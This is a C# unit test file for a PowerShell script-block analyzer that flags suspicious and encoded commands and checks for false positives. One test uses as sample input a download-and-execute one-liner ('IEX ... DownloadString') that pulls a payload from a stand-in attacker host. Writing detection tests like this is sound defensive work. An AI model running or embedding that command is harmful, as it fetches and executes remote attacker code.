using System.Linq;
using FluentAssertions;
using Solo.Core.Models;
using Solo.Core.Services.Analyzers;
using Xunit;

namespace Solo.Core.Tests;

public class PowerShellAnalyzerTests
{
    [Fact]
    public void DetectsSuspiciousScript_WhenIEXKeyword()
    {
        var analyzer = new PowerShellAnalyzer();
        var record = TestHelpers.PowerShellScript(
            "IEX (New-Object Net.WebClient).DownloadString('http://attacker/payload.ps1')");

        var detections = analyzer.OnRecord(record).ToList();

        detections.Should().Contain(d => d.RuleId == "SUSPICIOUS_PS_4104");
        detections.First(d => d.RuleId == "SUSPICIOUS_PS_4104")
                  .Severity.Should().Be(DetectionSeverity.High);
    }

    [Fact]
    public void DetectsEncodedScript_WhenLongBase64Present()
    {
        var analyzer = new PowerShellAnalyzer();
        // 250 chars of base64-looking payload.
        var b64 = new string('A', 250);
        var record = TestHelpers.PowerShellScript($"$x = '{b64}'");

        var detections = analyzer.OnRecord(record).ToList();

        detections.Should().Contain(d => d.RuleId == "ENCODED_PS_4104");
    }

    [Fact]
    public void DoesNotFalsePositive_OnPlainScriptBlock()
    {
        var analyzer = new PowerShellAnalyzer();
        var record = TestHelpers.PowerShellScript(
            "Get-Process | Where-Object { $_.WorkingSet -gt 1MB } | Sort-Object Name");

        var detections = analyzer.OnRecord(record).ToList();

        detections.Should().BeEmpty();
    }

    [Fact]
    public void DoesNotFalsePositive_WhenIexIsSubstringInsideAnotherWord()
    {
        var analyzer = new PowerShellAnalyzer();
        var record = TestHelpers.PowerShellScript(
            "Write-Output 'prefix_iex_suffix experience complex'");

        var detections = analyzer.OnRecord(record).ToList();

        detections.Should().BeEmpty();
    }
}
